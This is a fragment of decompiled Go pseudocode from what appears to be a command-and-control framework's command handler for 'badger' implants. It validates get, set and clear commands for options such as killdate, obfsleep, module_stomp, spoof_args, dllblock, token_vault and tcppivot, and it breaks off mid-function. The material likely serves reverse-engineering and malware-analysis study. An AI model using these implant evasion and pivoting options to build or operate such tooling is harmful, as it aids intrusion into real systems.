  v1007 = runtime.mapaccess2_faststr(&`RTYPE_map[string]interface {}`, qword_B590B0, v987, v989);
  if ( v1007._1 == 0 )
  {
    v15 = 0;
    v16 = false;
    goto LABEL_21;
  }
  if ( *(RTYPE **)v1007._0 != &`RTYPE_map[string]interface {}` )
    runtime.panicdottypeE(*(_QWORD *)v1007._0, &`RTYPE_map[string]interface {}`, &`RTYPE_interface {}`);
  v10 = (_QWORD *)runtime.mapaccess1_faststr(&`RTYPE_map[string]interface {}`, *(_QWORD *)(v1007._0 + 8LL), "b_type", 6);
  if ( (RTYPE *)*v10 != &RTYPE_string )
    runtime.panicdottypeE(*v10, &RTYPE_string, &`RTYPE_interface {}`);
  v11 = (__int64 *)v10[1];
  v12 = *v11;
  v13 = v11[1];
  v14 = v13 == 3;
  if ( v13 != 3 )
    goto LABEL_14;
  if ( *(_WORD *)v12 != 26989 )
  {
    v14 = true;
    goto LABEL_14;
  }
  if ( *(_BYTE *)(v12 + 2) != 110 )
  {
    v14 = true;
LABEL_14:
    v15 = 0;
    goto LABEL_15;
  }
  v14 = true;
  v15 = 1;
LABEL_15:
  v16 = v14 && *(_WORD *)v12 == 25966 && *(_BYTE *)(v12 + 2) == 116;
LABEL_21:
  memset(v975, 0, sizeof(v975));
  if ( v666 == 0 )
    runtime.panicIndex(0, &RTYPE_string, 0);
  v657 = v15;
  v656 = v16;
  v1008 = runtime.mapaccess2_faststr(&`RTYPE_map[string]main.badger_cmd_struct`, qword_B591D0, *v842, v842[1]);
  qmemcpy(v975, (const void *)v1008._0, sizeof(v975));
  qmemcpy(v973, v975, sizeof(v973));
  if ( v1008._1 != 0 )
  {
    v918 = v973[13];
    v775 = v973[14];
    v819 = strings.Index(3, v23, v975[0], &unk_84C105);
    v28 = strings.Index(3, v27, v26, &unk_84C108);
    v24 = v819 >= 0;
    LOBYTE(v25) = v28 >= 0;
  }
  else
  {
    v24 = false;
    LODWORD(v25) = 0;
  }
  v29 = (unsigned int)__sync_sub_and_fetch((volatile signed __int32 *)&stru_B898E8, 1);
  if ( (_DWORD)v29 != 0 )
  {
    v659 = v24;
    v658 = (unsigned __int8)v25;
    `sync.(*Mutex).unlockSlow`(&stru_B898E8, v29);
    v24 = v659;
    LODWORD(v25) = v658;
  }
  v30 = v842;
  v31 = v842[1];
  v32 = *v842;
  if ( v31 == 14
    && *(_QWORD *)v32 == 0x637474656B636F73LL
    && *(_DWORD *)(v32 + 8) == 1702059888
    && *(_WORD *)(v32 + 12) == 25710
    || v31 == 13
    && (*(_QWORD *)v32 == 0x706475736B636F73LL && *(_DWORD *)(v32 + 8) == 1768843615 && *(_BYTE *)(v32 + 12) == 116
     || *(_QWORD *)v32 == 0x706374736B636F73LL && *(_DWORD *)(v32 + 8) == 1768843615 && *(_BYTE *)(v32 + 12) == 116) )
  {
    LODWORD(v25) = 1;
  }
  if ( v657 != 0 && !v24 )
  {
    v654 = 0;
    v953._0 = "(err - invalid command for 'min' badger)";
    v953._1 = 40;
    runtime.deferreturn(
      (unsigned int)"(err - invalid command for 'min' badger)",
      v29,
      (_DWORD)v17,
      v22,
      (_DWORD)v25,
      (_DWORD)v18,
      v19,
      v20,
      v21);
    result._0 = v654;
    result._2 = v953._1;
    result._1 = v953._0;
    return result;
  }
  if ( v656 && (_BYTE)v25 == 0 )
  {
    v654 = 0;
    v953._0 = "(err - invalid command for 'net' badger)";
    v953._1 = 40;
    runtime.deferreturn(
      (unsigned int)"(err - invalid command for 'net' badger)",
      v29,
      (_DWORD)v17,
      v22,
      (_DWORD)v25,
      (_DWORD)v18,
      v19,
      v20,
      v21);
    result._0 = v654;
    result._2 = v953._1;
    result._1 = v953._0;
    return result;
  }
  if ( v999 != 0 )
  {
    v36 = v666;
    goto LABEL_56;
  }
  v36 = v666;
  if ( v666 > 1 && v842[3] == 0 )
  {
    v37 = 0;
    goto LABEL_55;
  }
  memset(v975, 0, sizeof(v975));
  v1009 = runtime.mapaccess2_faststr(&`RTYPE_map[string]main.badger_cmd_struct`, qword_B591D0, *v842, v842[1]);
  LOBYTE(v29) = v1009._1;
  qmemcpy(v975, (const void *)v1009._0, sizeof(v975));
  qmemcpy(v974, v975, sizeof(v974));
  if ( v1009._1 != 0 )
  {
    v36 = v666;
    if ( v974[12] > v666 )
    {
      v30 = v842;
      v37 = 0;
      goto LABEL_55;
    }
  }
  else
  {
    v36 = v666;
  }
  v30 = v842;
  v37 = 1;
LABEL_55:
  if ( v37 == 0 )
  {
    v654 = 0;
    v953._0 = "(err - invalid command)";
    v953._1 = 23;
    runtime.deferreturn(
      (unsigned int)"(err - invalid command)",
      v29,
      (_DWORD)v17,
      v22,
      (_DWORD)v25,
      (_DWORD)v18,
      v19,
      v20,
      v21);
    result._0 = v654;
    result._2 = v953._1;
    result._1 = v953._0;
    return result;
  }
LABEL_56:
  if ( v30[1] == 7 )
  {
    v38 = (_DWORD *)*v30;
    if ( *(_DWORD *)*v30 == 1601463662 )
    {
      if ( *((_WORD *)v38 + 2) == 29557 )
      {
        if ( *((_BYTE *)v38 + 6) == 101 )
        {
          if ( v36 == 3 && v30[3] == 3 && *(_WORD *)(v39 = v30[2]) == 25956 && *(_BYTE *)(v39 + 2) == 108 )
          {
            v1010 = runtime.concatstring2(0, "net_use 0 ", 10, v30[4], v30[5]);
            v893 = (const char *)v1010._0;
            v727 = v1010._1;
            v1232 = strings.genSplit(v1010._0, v1010._1, &unk_910A68, 1, 0, -1);
            v581 = (_QWORD *)v1232._0;
            v29 = v1232._1;
            v17 = (char *)v1232._2;
            v40 = v727;
            v25 = v893;
          }
          else
          {
            if ( v36 < 4 )
              goto LABEL_360;
            if ( v30[3] != 3 )
              goto LABEL_360;
            v41 = v30[2];
            if ( *(_WORD *)v41 != 25697 || *(_BYTE *)(v41 + 2) != 100 )
              goto LABEL_360;
            v1011 = runtime.concatstring4(0, "net_use 1 ", 10, v30[4], v30[5], &unk_910A68, 1, v30[6], v30[7]);
            v582 = (const char *)v1011._0;
            v583 = v1011._1;
            if ( v666 >= 6 )
            {
              v818 = v1011._1;
              v952 = (uint8 *)v1011._0;
              v1012 = strings.Join(v842 + 10, v666 - 5, v668 - 5, &unk_910A68, 1);
              v1013 = runtime.concatstring5(
                        0,
                        (_DWORD)v952,
                        v818,
                        (unsigned int)&unk_910A68,
                        1,
                        v842[8],
                        v842[9],
                        (unsigned int)&unk_910A68,
                        1,
                        v1012._0,
                        v1012._1);
              v582 = (const char *)v1013._0;
              v583 = v1013._1;
            }
            v726 = v583;
            v892 = v582;
            v1233 = strings.genSplit(v582, v583, &unk_910A68, 1, 0, -1);
            v581 = (_QWORD *)v1233._0;
            v29 = v1233._1;
            v17 = (char *)v1233._2;
            v40 = v726;
            v25 = v892;
          }
        }
        else
        {
          v29 = v36;
          v581 = v30;
          v17 = v668;
          v40 = v993;
          v25 = v991;
        }
      }
      else
      {
        v29 = v36;
        v581 = v30;
        v17 = v668;
        v40 = v993;
        v25 = v991;
      }
    }
    else
    {
      v29 = v36;
      v581 = v30;
      v17 = v668;
      v40 = v993;
      v25 = v991;
    }
  }
  else
  {
    v29 = v36;
    v581 = v30;
    v17 = v668;
    v40 = v993;
    v25 = v991;
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 3 )
  {
    v42 = (_QWORD *)*v581;
    if ( *(_WORD *)*v581 == 25959 && *((_BYTE *)v42 + 2) == 116 )
    {
      if ( v29 != 2 )
        goto LABEL_360;
      v865 = v581;
      v1014 = runtime.concatstring2(0, v42, 3, &unk_910A68, 1);
      v46 = v865[3];
      v47 = v865[2];
      if ( v46 == 9 && *(_QWORD *)v47 == 0x64616F6C6E776F64LL && *(_BYTE *)(v47 + 8) == 115 )
      {
        v1015 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_90EFF8, 1);
        v584 = (const char *)v1015._0;
        v585 = v1015._1;
      }
      else if ( v46 == 6 && *(_DWORD *)v47 == 1701994864 && *(_WORD *)(v47 + 4) == 29806 )
      {
        v1016 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_90F000, 1);
        v584 = (const char *)v1016._0;
        v585 = v1016._1;
      }
      else
      {
        if ( v46 == 5 )
        {
          if ( *(_DWORD *)v47 == 1802723700 && *(_BYTE *)(v47 + 4) == 115 )
          {
            v1017 = runtime.concatstring2(0, v1014._0, v1014._1, L"3", 1);
            v584 = (const char *)v1017._0;
            v585 = v1017._1;
            goto LABEL_175;
          }
          if ( *(_DWORD *)v47 == 1818847331 && *(_BYTE *)(v47 + 4) == 100 )
          {
            v1018 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_90F008, 1);
            v584 = (const char *)v1018._0;
            v585 = v1018._1;
            goto LABEL_175;
          }
        }
        if ( v46 == 8 && *(_QWORD *)v47 == 0x746F766970706374LL )
        {
          v1019 = runtime.concatstring2(0, v1014._0, v1014._1, L"5", 1);
          v584 = (const char *)v1019._0;
          v585 = v1019._1;
        }
        else
        {
          if ( v46 == 10 )
          {
            if ( *(_QWORD *)v47 == 0x72615F666F6F7073LL )
            {
              if ( *(_WORD *)(v47 + 8) == 29543 )
              {
                v1020 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_910A70, 1);
                v584 = (const char *)v1020._0;
                v585 = v1020._1;
                goto LABEL_175;
              }
              v48 = false;
            }
            else
            {
              v48 = false;
            }
          }
          else
          {
            v48 = v46 == 6;
          }
          if ( v48 )
          {
            if ( *(_DWORD *)v47 == 1819042157 )
            {
              if ( *(_WORD *)(v47 + 4) == 25455 )
              {
                v1021 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_910A78, 1);
                v584 = (const char *)v1021._0;
                v585 = v1021._1;
                goto LABEL_175;
              }
              v49 = v46 == 8;
            }
            else
            {
              v49 = v46 == 8;
            }
          }
          else
          {
            v49 = v46 == 8;
          }
          if ( v49 )
          {
            if ( *(_QWORD *)v47 == 0x7865646165726874LL )
            {
              v1022 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_90F010, 1);
              v584 = (const char *)v1022._0;
              v585 = v1022._1;
              goto LABEL_175;
            }
            v50 = v46 == 9;
          }
          else
          {
            v50 = v46 == 9;
          }
          if ( v50 && *(_QWORD *)v47 == 0x69666E6F63696D77LL && *(_BYTE *)(v47 + 8) == 103 )
          {
            v1023 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_910A80, 1);
            v584 = (const char *)v1023._0;
            v585 = v1023._1;
          }
          else
          {
            if ( v46 == 11 )
            {
              if ( *(_QWORD *)v47 == 0x61765F6E656B6F74LL )
              {
                if ( *(_WORD *)(v47 + 8) == 27765 )
                {
                  if ( *(_BYTE *)(v47 + 10) == 116 )
                  {
                    v1024 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFD1, 2);
                    v584 = (const char *)v1024._0;
                    v585 = v1024._1;
                    goto LABEL_175;
                  }
                  v51 = false;
                }
                else
                {
                  v51 = false;
                }
              }
              else
              {
                v51 = false;
              }
            }
            else
            {
              v51 = v46 == 8;
            }
            if ( v51 && *(_QWORD *)v47 == 0x657461646C6C696BLL )
            {
              v1025 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFD3, 2);
              v584 = (const char *)v1025._0;
              v585 = v1025._1;
            }
            else if ( v46 == 3 && *(_WORD *)v47 == 28261 && *(_BYTE *)(v47 + 2) == 118 )
            {
              v1026 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFD5, 2);
              v584 = (const char *)v1026._0;
              v585 = v1026._1;
            }
            else
            {
              if ( v46 == 13 )
              {
                if ( *(_QWORD *)v47 == 0x64615F7472617473LL )
                {
                  if ( *(_DWORD *)(v47 + 8) == 1936028260 )
                  {
                    if ( *(_BYTE *)(v47 + 12) == 115 )
                    {
                      v1027 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFD7, 2);
                      v584 = (const char *)v1027._0;
                      v585 = v1027._1;
                      goto LABEL_175;
                    }
                    v52 = false;
                  }
                  else
                  {
                    v52 = false;
                  }
                }
                else
                {
                  v52 = false;
                }
              }
              else
              {
                v52 = v46 == 8;
              }
              if ( v52 && *(_QWORD *)v47 == 0x7065656C7366626FLL )
              {
                v1028 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFD9, 2);
                v584 = (const char *)v1028._0;
                v585 = v1028._1;
              }
              else
              {
                if ( v46 != 12 || *(_QWORD *)v47 != 0x735F656C75646F6DLL || *(_DWORD *)(v47 + 8) != 1886220148 )
                {
                  if ( v46 == 14 )
                  {
                    if ( *(_QWORD *)v47 == 0x6C656E69746E6573LL )
                    {
                      if ( *(_DWORD *)(v47 + 8) == 1701606239 )
                      {
                        if ( *(_WORD *)(v47 + 12) == 28773 )
                        {
                          v1030 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFDD, 2);
                          v584 = (const char *)v1030._0;
                          v585 = v1030._1;
                          goto LABEL_175;
                        }
                        v53 = false;
                      }
                      else
                      {
                        v53 = false;
                      }
                    }
                    else
                    {
                      v53 = false;
                    }
                  }
                  else
                  {
                    v53 = v46 == 3;
                  }
                  if ( v53 )
                  {
                    if ( *(_WORD *)v47 == 28530 )
                    {
                      if ( *(_BYTE *)(v47 + 2) == 112 )
                      {
                        v1031 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFDF, 2);
                        v584 = (const char *)v1031._0;
                        v585 = v1031._1;
                        goto LABEL_175;
                      }
                      v54 = v46 == 12;
                    }
                    else
                    {
                      v54 = v46 == 12;
                    }
                  }
                  else
                  {
                    v54 = v46 == 12;
                  }
                  if ( !v54
                    || (LODWORD(v46) = 1919838583, *(_QWORD *)v47 != 0x6F635F6D726E6977LL)
                    || *(_DWORD *)(v47 + 8) != 1734960750 )
                  {
                    v654 = 0;
                    v953._0 = "(err - invalid argument)";
                    v953._1 = 24;
                    runtime.deferreturn(
                      (unsigned int)"(err - invalid argument)",
                      v1014._1,
                      v43,
                      v44,
                      v45,
                      v46,
                      1953391987,
                      1869574259,
                      1701996660);
                    result._0 = v654;
                    result._2 = v953._1;
                    result._1 = v953._0;
                    return result;
                  }
                  v1032 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFE1, 2);
                  v584 = (const char *)v1032._0;
                  v585 = v1032._1;
                  goto LABEL_175;
                }
                v1029 = runtime.concatstring2(0, v1014._0, v1014._1, &unk_84BFDB, 2);
                v584 = (const char *)v1029._0;
                v585 = v1029._1;
              }
            }
          }
        }
      }
LABEL_175:
      v725 = v585;
      v891 = v584;
      v1234 = strings.genSplit(v584, v585, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1234._0;
      v29 = v1234._1;
      v17 = (char *)v1234._2;
      v40 = v725;
      v25 = v891;
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 5 )
  {
    v55 = *v581;
    if ( *(_DWORD *)*v581 == 1634036835 && *(_BYTE *)(v55 + 4) == 114 )
    {
      if ( v29 != 2 )
        goto LABEL_360;
      v951 = (char *)v581;
      v1033 = runtime.concatstring2(0, v55, 5, &unk_910A68, 1);
      v59 = *((_QWORD *)v951 + 3);
      v60 = *((_QWORD *)v951 + 2);
      if ( v59 == 8 && *(_QWORD *)v60 == 0x74726F706D697370LL )
      {
        v1034 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_90EFF8, 1);
        v586 = (const char *)v1034._0;
        v587 = v1034._1;
      }
      else if ( v59 == 6 && *(_DWORD *)v60 == 1701994864 && *(_WORD *)(v60 + 4) == 29806 )
      {
        v1035 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_90F000, 1);
        v586 = (const char *)v1035._0;
        v587 = v1035._1;
      }
      else if ( v59 == 5 && *(_DWORD *)v60 == 1818847331 && *(_BYTE *)(v60 + 4) == 100 )
      {
        v1036 = runtime.concatstring2(0, v1033._0, v1033._1, L"3", 1);
        v586 = (const char *)v1036._0;
        v587 = v1036._1;
      }
      else
      {
        if ( v59 == 10 )
        {
          if ( *(_QWORD *)v60 == 0x72615F666F6F7073LL )
          {
            if ( *(_WORD *)(v60 + 8) == 29543 )
            {
              v1037 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_90F008, 1);
              v586 = (const char *)v1037._0;
              v587 = v1037._1;
              goto LABEL_232;
            }
            v61 = false;
          }
          else
          {
            v61 = false;
          }
        }
        else
        {
          v61 = v59 == 8;
        }
        if ( v61 && *(_QWORD *)v60 == 0x6B636F6C626C6C64LL )
        {
          v1038 = runtime.concatstring2(0, v1033._0, v1033._1, L"5", 1);
          v586 = (const char *)v1038._0;
          v587 = v1038._1;
        }
        else
        {
          if ( v59 == 9 )
          {
            if ( *(_QWORD *)v60 == 0x69666E6F63696D77LL )
            {
              if ( *(_BYTE *)(v60 + 8) == 103 )
              {
                v1039 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_910A70, 1);
                v586 = (const char *)v1039._0;
                v587 = v1039._1;
                goto LABEL_232;
              }
              v62 = false;
            }
            else
            {
              v62 = false;
            }
          }
          else
          {
            v62 = v59 == 5;
          }
          if ( v62 && *(_DWORD *)v60 == 1819631990 && *(_BYTE *)(v60 + 4) == 116 )
          {
            v1040 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_910A78, 1);
            v586 = (const char *)v1040._0;
            v587 = v1040._1;
          }
          else
          {
            if ( v59 == 3 )
            {
              if ( *(_WORD *)v60 == 26211 )
              {
                if ( *(_BYTE *)(v60 + 2) == 103 )
                {
                  v1041 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_90F010, 1);
                  v586 = (const char *)v1041._0;
                  v587 = v1041._1;
                  goto LABEL_232;
                }
                v63 = false;
              }
              else
              {
                v63 = false;
              }
            }
            else
            {
              v63 = v59 == 8;
            }
            if ( !v63 || *(_QWORD *)v60 != 0x7367726166666F63LL )
            {
              if ( v59 == 12 )
              {
                if ( *(_QWORD *)v60 == 0x735F656C75646F6DLL && *(_DWORD *)(v60 + 8) == 1886220148 )
                {
                  v1043 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_84BFD1, 2);
                  v586 = (const char *)v1043._0;
                  v587 = v1043._1;
                  goto LABEL_232;
                }
                LODWORD(v59) = 1919838583;
                if ( *(_QWORD *)v60 == 0x6F635F6D726E6977LL && *(_DWORD *)(v60 + 8) == 1734960750 )
                {
                  v1044 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_84BFD3, 2);
                  v586 = (const char *)v1044._0;
                  v587 = v1044._1;
                  goto LABEL_232;
                }
              }
              v654 = 0;
              v953._0 = "(err - invalid argument)";
              v953._1 = 24;
              runtime.deferreturn(
                (unsigned int)"(err - invalid argument)",
                v1033._1,
                v56,
                v57,
                v58,
                v59,
                1835627376,
                1869574259,
                1651272804);
              result._0 = v654;
              result._2 = v953._1;
              result._1 = v953._0;
              return result;
            }
            v1042 = runtime.concatstring2(0, v1033._0, v1033._1, &unk_910A80, 1);
            v586 = (const char *)v1042._0;
            v587 = v1042._1;
          }
        }
      }
LABEL_232:
      v724 = v587;
      v890 = v586;
      v1235 = strings.genSplit(v586, v587, &unk_910A68, 1, 0, -1);
      v581 = (_QWORD *)v1235._0;
      v29 = v1235._1;
      v17 = (char *)v1235._2;
      v40 = v724;
      v25 = v890;
    }
  }
  if ( v29 == 0 )
    runtime.panicIndex(0, 0, 0);
  if ( v581[1] == 3 )
  {
    v64 = *v581;
    if ( *(_WORD *)*v581 == 25971 )
    {
      if ( *(_BYTE *)(v64 + 2) == 116 )
      {
        if ( v29 < 2 )
          goto LABEL_360;
        v693 = v17;
        v692 = v29;
        v950 = v581;
        v1045 = runtime.concatstring2(0, v64, 3, &unk_910A68, 1);
        v69 = v950[3];
        v70 = v950[2];
        if ( v69 == 8 && *(_QWORD *)v70 == 0x6B636F6C626C6C64LL )
        {
          v1046 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_90EFF8, 1);
          v71 = v1046._1;
          v72 = (uint8 *)v1046._0;
          v73 = v993;
          v74 = (char *)v991;
LABEL_370:
          v785 = v73;
          v926 = v74;
          v723 = v71;
          v889 = (const char *)v72;
          v1236 = strings.genSplit(v72, v71, &unk_910A68, 1, 0, -1);
          v581 = (_QWORD *)v1236._0;
          v29 = v1236._1;
          v17 = (char *)v1236._2;
          v40 = v723;
          v25 = v889;
          v22 = v785;
          v18 = v926;
          goto LABEL_377;
        }
        if ( v69 == 6 )
        {
          if ( *(_DWORD *)v70 == 1819042157 )
          {
            if ( *(_WORD *)(v70 + 4) == 25455 )
            {
              v1047 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFE3, 2);
              LODWORD(v29) = v1047._1;
              if ( v692 != 3 )
                goto LABEL_360;
              v1048 = runtime.concatstring2(0, v1047._0, v1047._1, v950[4], v950[5]);
              v71 = v1048._1;
              v72 = (uint8 *)v1048._0;
              v73 = v993;
              v74 = (char *)v991;
              goto LABEL_370;
            }
            v75 = false;
          }
          else
          {
            v75 = false;
          }
        }
        else
        {
          v75 = v69 == 8;
        }
        if ( v75 )
        {
          if ( *(_QWORD *)v70 == 0x7865646165726874LL )
          {
            v1049 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFE5, 2);
            LODWORD(v29) = v1049._1;
            if ( v692 != 3 )
              goto LABEL_360;
            v1050 = runtime.concatstring2(0, v1049._0, v1049._1, v950[4], v950[5]);
            v71 = v1050._1;
            v72 = (uint8 *)v1050._0;
            v73 = v993;
            v74 = (char *)v991;
            goto LABEL_370;
          }
          v76 = v69 == 6;
        }
        else
        {
          v76 = v69 == 6;
        }
        if ( v76 && *(_DWORD *)v70 == 1701994864 && *(_WORD *)(v70 + 4) == 29806 )
        {
          v1051 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFE7, 2);
          LODWORD(v29) = v1051._1;
          if ( v692 != 3 )
            goto LABEL_360;
          v1052 = runtime.concatstring2(0, v1051._0, v1051._1, v950[4], v950[5]);
          v71 = v1052._1;
          v72 = (uint8 *)v1052._0;
          v73 = v993;
          v74 = (char *)v991;
          goto LABEL_370;
        }
        if ( v69 == 5 && *(_DWORD *)v70 == 1818847331 && *(_BYTE *)(v70 + 4) == 100 )
        {
          v1053 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFE9, 2);
          LODWORD(v29) = v1053._1;
          if ( v692 < 3 )
            goto LABEL_360;
          v819 = v1053._1;
          v952 = (uint8 *)v1053._0;
          v1054 = strings.Join(v950 + 4, v692 - 2, v693 - 2, &unk_910A68, 1);
          v1055 = runtime.concatstring2(0, v952, v819, v1054._0, v1054._1);
          v71 = v1055._1;
          v72 = (uint8 *)v1055._0;
          v73 = v993;
          v74 = (char *)v991;
          goto LABEL_370;
        }
        if ( v69 == 10 && *(_QWORD *)v70 == 0x72615F666F6F7073LL && *(_WORD *)(v70 + 8) == 29543 )
        {
          v1056 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFEB, 2);
          LODWORD(v29) = v1056._1;
          if ( v692 < 3 )
            goto LABEL_360;
          v819 = v1056._1;
          v952 = (uint8 *)v1056._0;
          v1057 = strings.Join((char *)v950 + (((2 - (__int64)v693) >> 63) & 0x20), v692 - 2, v693 - 2, &unk_910A68, 1);
          v1058 = runtime.concatstring2(0, v952, v819, v1057._0, v1057._1);
          v71 = v1058._1;
          v72 = (uint8 *)v1058._0;
          v73 = v993;
          v74 = (char *)v991;
          goto LABEL_370;
        }
        if ( v69 == 9 )
        {
          if ( *(_QWORD *)v70 == 0x69666E6F63696D77LL )
          {
            if ( *(_BYTE *)(v70 + 8) == 103 )
            {
              v1059 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFED, 2);
              LODWORD(v29) = v1059._1;
              if ( v692 < 3 )
                goto LABEL_360;
              v952 = (uint8 *)v1059._0;
              v819 = v1059._1;
              v1060 = strings.Join(
                        (char *)v950 + (((2 - (__int64)v693) >> 63) & 0x20),
                        v692 - 2,
                        v693 - 2,
                        &unk_910A68,
                        1);
              v1061 = runtime.concatstring2(0, v952, v819, v1060._0, v1060._1);
              v71 = v1061._1;
              v72 = (uint8 *)v1061._0;
              v73 = v993;
              v74 = (char *)v991;
              goto LABEL_370;
            }
            v77 = false;
          }
          else
          {
            v77 = false;
          }
        }
        else
        {
          v77 = v69 == 8;
        }
        if ( v77 && *(_QWORD *)v70 == 0x657461646C6C696BLL )
        {
          v1062 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84BFEF, 2);
          LODWORD(v29) = v1062._1;
          if ( v692 < 7 )
            goto LABEL_360;
          v952 = (uint8 *)v1062._0;
          v819 = v1062._1;
          v1063 = strings.Join((char *)v950 + (((2 - (__int64)v693) >> 63) & 0x20), v692 - 2, v693 - 2, &unk_910A68, 1);
          v905 = v1063._0;
          v754 = v1063._1;
          v1286 = time.Parse("02 Jan 06 15:04 MST", 19, v1063._0, v1063._1);
          v588 = v1286._1;
          if ( v1286._3 != 0 )
          {
            v654 = 0;
            v953._0 = "(err - invalid RFC822 time format: Eg: \"18 Sep 21 12:45 IST\")";
            v953._1 = 61;
            runtime.deferreturn(
              (unsigned int)"(err - invalid RFC822 time format: Eg: \"18 Sep 21 12:45 IST\")",
              v1286._1,
              v1286._2,
              v1286._3,
              v78,
              v79,
              v80,
              v81,
              v82);
            result._0 = v654;
            result._2 = v953._1;
            result._1 = v953._0;
            return result;
          }
          v957 = v1286._0;
          v958 = v1286._1;
          v959 = v1286._2;
          if ( v1286._0 < 0 )
            v588 = ((unsigned __int64)(2LL * v1286._0) >> 31) + 0xDD7B17F80LL;
          v956 = 0;
          v669 = v588 - 0xE7791F700LL;
          v83 = runtime.convT64(v588 - 0xE7791F700LL);
          *(_QWORD *)&v956 = &RTYPE_int64;
          *((_QWORD *)&v956 + 1) = v83;
          v1064 = fmt.Sprintf(&unk_84BFF1, 2, &v956, 1, 1);
          v1065 = runtime.concatstring2(0, v952, v819, v1064._0, v1064._1);
          v952 = (uint8 *)v1065._0;
          v819 = v1065._1;
          v960 = 0;
          v961 = 0;
          v84 = runtime.convTstring(v905, v754);
          *(_QWORD *)&v960 = &RTYPE_string;
          *((_QWORD *)&v960 + 1) = v84;
          v85 = runtime.convT64(v669);
          *(_QWORD *)&v961 = &RTYPE_int64;
          *((_QWORD *)&v961 + 1) = v85;
          v1066 = fmt.Sprintf("set killdate %s (%d)", 20, &v960, 2, 2);
          v74 = (char *)v1066._0;
          v73 = v1066._1;
          v71 = v819;
          v72 = v952;
          goto LABEL_370;
        }
        if ( v69 == 3 )
        {
          if ( *(_WORD *)v70 == 26211 && *(_BYTE *)(v70 + 2) == 103 )
          {
            v1067 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_910A80, 1);
            v589 = (uint8 *)v1067._0;
            v590 = v1067._1;
LABEL_369:
            v71 = v590;
            v72 = v589;
            v73 = v993;
            v74 = (char *)v991;
            goto LABEL_370;
          }
          if ( *(_WORD *)v70 == 28261 && *(_BYTE *)(v70 + 2) == 118 )
          {
            v1068 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84C10B, 3);
            LODWORD(v29) = v1068._1;
            if ( v692 < 4 )
              goto LABEL_360;
            v819 = v1068._1;
            v952 = (uint8 *)v1068._0;
            v1069 = strings.Join(
                      (char *)v950 + (((2 - (__int64)v693) >> 63) & 0x20),
                      v692 - 2,
                      v693 - 2,
                      &unk_910A68,
                      1);
            v1070 = runtime.concatstring2(0, v952, v819, v1069._0, v1069._1);
            v589 = (uint8 *)v1070._0;
            v590 = v1070._1;
            goto LABEL_369;
          }
        }
        if ( v69 == 14
          && *(_QWORD *)v70 == 0x6C656E69746E6573LL
          && *(_DWORD *)(v70 + 8) == 1701606239
          && *(_WORD *)(v70 + 12) == 28773 )
        {
          v1071 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84C10E, 3);
          LODWORD(v29) = v1071._1;
          if ( v692 < 3 )
            goto LABEL_360;
          v819 = v1071._1;
          v952 = (uint8 *)v1071._0;
          v1072 = strings.Join((char *)v950 + (((2 - (__int64)v693) >> 63) & 0x20), v692 - 2, v693 - 2, &unk_910A68, 1);
          v1073 = runtime.concatstring2(0, v952, v819, v1072._0, v1072._1);
          v589 = (uint8 *)v1073._0;
          v590 = v1073._1;
          goto LABEL_369;
        }
        if ( v69 == 12 )
        {
          v68 = 1969516397;
          if ( *(_QWORD *)v70 == 0x735F656C75646F6DLL )
          {
            if ( *(_DWORD *)(v70 + 8) == 1886220148 )
            {
              v1074 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84C111, 3);
              LODWORD(v29) = v1074._1;
              if ( v692 != 3 )
                goto LABEL_360;
              v1075 = runtime.concatstring2(0, v1074._0, v1074._1, v950[4], v950[5]);
              v589 = (uint8 *)v1075._0;
              v590 = v1075._1;
              goto LABEL_369;
            }
            v86 = false;
          }
          else
          {
            v86 = false;
          }
        }
        else
        {
          v86 = v69 == 8;
        }
        if ( v86 )
        {
          v68 = 1936089711;
          if ( *(_QWORD *)v70 == 0x7065656C7366626FLL )
          {
            v1076 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84C114, 3);
            LODWORD(v29) = v1076._1;
            if ( v692 != 3 )
              goto LABEL_360;
            v1077 = runtime.concatstring2(0, v1076._0, v1076._1, v950[4], v950[5]);
            v589 = (uint8 *)v1077._0;
            v590 = v1077._1;
            goto LABEL_369;
          }
        }
        if ( v69 == 13 )
        {
          v68 = 1918989427;
          if ( *(_QWORD *)v70 == 0x64615F7472617473LL )
          {
            if ( *(_DWORD *)(v70 + 8) == 1936028260 )
            {
              if ( *(_BYTE *)(v70 + 12) == 115 )
              {
                v1078 = runtime.concatstring2(0, v1045._0, v1045._1, &unk_84C117, 3);
                LODWORD(v29) = v1078._1;
                if ( v692 != 3 )
                  goto LABEL_360;
